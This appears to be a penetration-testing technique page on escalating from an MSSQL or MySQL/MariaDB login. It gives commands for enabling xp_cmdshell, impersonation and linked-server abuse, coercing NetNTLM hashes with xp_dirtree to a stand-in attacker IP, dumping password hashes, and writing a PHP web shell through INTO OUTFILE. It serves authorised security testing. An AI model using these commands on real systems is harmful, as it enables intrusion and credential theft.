---
tool: Database attacks
slug: database-attacks
kind: technique
stages: [pre-compromise]
group: service-enum
order: 65
targets: [windows, linux]
category: MSSQL and MySQL from a login
platforms: [linux, network]
services: [mssql, mysql]
ports: [1433, 3306]
tags: [mssql, mysql, mariadb, sqlcmd, xp_cmdshell, linked-servers, openquery, command-execution, impersonation, execute-as, xp_dirtree, openrowset, file-read, enumeration]
attack: [T1190, T1059, T1078]
summary: Once you have a database login, turn it into command execution and credentials. On MSSQL that means xp_cmdshell, impersonation and linked servers; on MySQL/MariaDB, dumping the account hashes and reading or writing files. The database is often the shortest path from a weak credential to a shell.
references:
  - The Hacker Recipes: MSSQL | https://www.thehacker.recipes/infra/protocols/mssql
  - HackTricks pentesting MSSQL | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html
---

## When to reach for it

You have a database credential from a config file, a spray or SQL injection, and want more than data. MSSQL runs as a service account (often with `SeImpersonatePrivilege`), so command execution there is a strong foothold. MySQL rarely runs code directly but can read local files and, with `FILE` privilege and a writable web root, drop a shell.

## MSSQL

MSSQL is the richest database target on Windows: a single login is often a stepping stone to SYSTEM on the host, to the files on it, and to *other* servers it trusts. Work through it in order — connect, find out who you are, then climb with command execution, impersonation or a linked server.

### Connect

`mssqlclient.py` (`impacket-mssqlclient` on Kali) is always on the attack box, so reach for it first. `sqsh` and `sqlcmd` are **not installed by default**: `sqsh` is `apt install sqsh`, and `sqlcmd` ships only with SSMS / SQL Server or Microsoft's `mssql-tools` package (`/opt/mssql-tools/bin/sqlcmd` on Linux). A bare username is SQL auth; adding `-windows-auth` or a domain/host uses Windows (AD) auth, and a local account is `.\user` or `SERVER\user`:

```bash
mssqlclient.py DOMAIN/user:pass@TARGET -windows-auth   # from Kali, over the network (always present)
sqsh -S TARGET -U user -P pass -h                       # Linux, if installed (apt install sqsh)
sqlcmd -S TARGET -U user -P pass                        # a Windows box with SSMS / mssql-tools
sqlcmd -S . -E                                          # ON the box after RDP: -E uses your own Windows login, no password
```

That last line is the step people miss. Once you are *on* a Windows host — say you RDP'd in with a weak account — `sqlcmd -S . -E` (or just `sqlcmd`) opens the local SQL Server as **your current Windows identity with no password** (`-E` is a trusted connection, `.` the local default instance). You are now inside SQL as that low-privileged user, ready to climb. `sqlcmd -Q "SELECT @@version"` runs one query and exits; interactively, type your statements then `GO` on its own line to send the batch.

### Know who you are

Every step below depends on your current rights, so check them first:

```sql
SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin');  -- your login, db user, and 1 if already sysadmin
```

### Enumerate the data

List databases and tables, then dump what looks interesting:

```sql
SELECT name FROM master.dbo.sysdatabases;                 -- list databases
SELECT table_name FROM <db>.INFORMATION_SCHEMA.TABLES;    -- its tables
SELECT * FROM users;                                      -- dump a table
```

### Command execution (xp_cmdshell)

If you are sysadmin, turn on `xp_cmdshell` and run OS commands as the SQL service account:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

### Impersonate another login (EXECUTE AS)

SQL Server can let one login *impersonate* another. A sysadmin can impersonate anyone by default; a lesser login can if it was granted `IMPERSONATE` on a target — so this is how you climb from a weak login towards `sa`. Find who you can become, switch to them, do the privileged thing, then `REVERT`:

```sql
-- who can I impersonate?
SELECT DISTINCT b.name
  FROM sys.server_permissions a
  INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
  WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'john';                               -- become that login for the rest of the session
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');        -- confirm you switched, and whether you gained sysadmin
REVERT;                                                  -- drop back to your own login when done
```

If the login you reach still is not sysadmin, repeat: impersonate someone *they* can impersonate. `EXECUTE AS` chains several hops deep, and each hop inherits the next login's rights — including its linked servers.

### Linked servers

A linked server is a standing connection one SQL Server holds to another, so you can run queries on the remote box *through* the one you are on. The catch that makes it an attack: the remote query runs as whatever login the link was configured with — frequently `sa` on that remote server. So a link can hand you sysadmin on a machine you never authenticated to. List the links, read through them with `OPENQUERY`, or run a statement with `EXECUTE (...) AT`:

```sql
SELECT srvname, isremote FROM sysservers;                -- isremote 0 = a linked (remote) server
EXEC sp_linkedservers;                                   -- the same list, friendlier output
-- check who you are ON the remote (often a sysadmin service login):
SELECT * FROM OPENQUERY([remote.srv], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');
-- run a statement on the remote (note the doubled '' to quote inside the string):
EXECUTE('EXEC sp_configure ''show advanced options'',1; RECONFIGURE; EXEC xp_cmdshell ''whoami'';') AT [remote.srv];
-- read a file on the remote through its (often sysadmin) link login:
EXECUTE('SELECT * FROM OPENROWSET(BULK N''C:/Users/Administrator/Desktop/flag.txt'', SINGLE_CLOB) AS x') AT [remote.srv];
```

Impersonation and linked servers combine, and that combination is the whole Hard assessment: RDP in as a weak user → `sqlcmd -E` as that user → `EXECUTE AS LOGIN = 'john'` (the login that holds the link) → `EXECUTE('... OPENROWSET(BULK ...) ...') AT [local.test.linked.srv]` to read the Administrator's file as the remote's sysadmin login. You never needed a password for `sa` — you borrowed John's link.

### Read files and capture hashes

```sql
SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x;  -- read a text file (needs BULKADMIN/sysadmin)
EXEC xp_dirtree '\\YOUR_IP\share', 1, 1;                                 -- SQL authenticates to you -> catch NetNTLM at Responder / impacket-smbserver
```

When `xp_cmdshell` is off and you are sysadmin, Ole Automation (`sp_configure 'Ole Automation Procedures', 1` then `sp_OACreate`/`sp_OAMethod`) can write a web shell into a served directory instead.

## MySQL / MariaDB

MariaDB is a MySQL fork on the same port and wire protocol, so the `mysql` client drives both; newer installs also ship a `mariadb` client that is identical to use:

```bash
mysql -h TARGET -u root -p                 # prompts for the password
mysql -h TARGET -u root -pPassword123      # inline — note there is NO space after -p
mariadb -h TARGET -u root -p               # MariaDB's own client, same flags
mysql -h TARGET -u root -p --skip-ssl      # (or --ssl=FALSE) if the TLS handshake is refused
```

Orient yourself, list the schema, then pull the account hashes:

```sql
SELECT version(), user(), @@hostname, @@datadir;  -- '10.x-MariaDB' vs '8.x', who/where you are
SHOW DATABASES;
USE app;  SHOW TABLES;  DESCRIBE users;           -- schema of the interesting database
SELECT * FROM users;                              -- dump a table
SELECT user, host, authentication_string FROM mysql.user;  -- password hashes to crack offline
SHOW GRANTS;                                      -- your privileges: look for FILE, ALL, GRANT OPTION
```

Read a local file and write a web shell into the document root (needs the `FILE` privilege and `secure_file_priv` empty):

```sql
SHOW VARIABLES LIKE 'secure_file_priv';    -- ''=anywhere, NULL=disabled, a path=only under there
SELECT LOAD_FILE('/etc/passwd');
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/s.php';       -- Linux web root
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE 'C:\\xampp\\htdocs\\s.php';  -- Windows/XAMPP (escape the backslashes)
```

Client quirks worth knowing:

- `-e "QUERY"` runs one query and exits (`mysql -h TARGET -u root -pPass -e "SHOW DATABASES;"`); interactively, end a statement with `;`, or `\G` for readable vertical output, and `\q` to quit.
- On a **MariaDB** host you already have a shell on, root usually authenticates through the `unix_socket` plugin, so `sudo mysql` logs in with **no password at all** — a common local privilege escalation when you can run it as root.
- Old MySQL 5.6.x servers carried an auth-bypass (CVE-2012-2122): retrying the *same* valid-user login a few hundred times could be accepted on a comparison bug — worth a scripted loop against a legacy target.

## Workflow

1. Confirm the service and privileges: `mssqlclient.py` then `SELECT IS_SRVROLEMEMBER('sysadmin');`, or enumerate impersonatable logins.
2. On MSSQL, enable `xp_cmdshell` (sysadmin) or impersonate / linked-server your way to it; catch the NetNTLM with `xp_dirtree` if direct exec is blocked.
3. On MySQL, read secrets with `LOAD_FILE` and drop a shell with `INTO OUTFILE` where the web root is writable.
4. Use the foothold or hash to escalate or move on.

## Notes

Enabling `xp_cmdshell`, impersonating logins and writing files all change server state and are logged, so confirm database abuse is in scope, prefer read-only checks first, and record what you enabled or wrote so it can be reverted. In-scope and authorised use only; credentials, hashes and files recovered here are sensitive loot to handle with the rest of the engagement data.
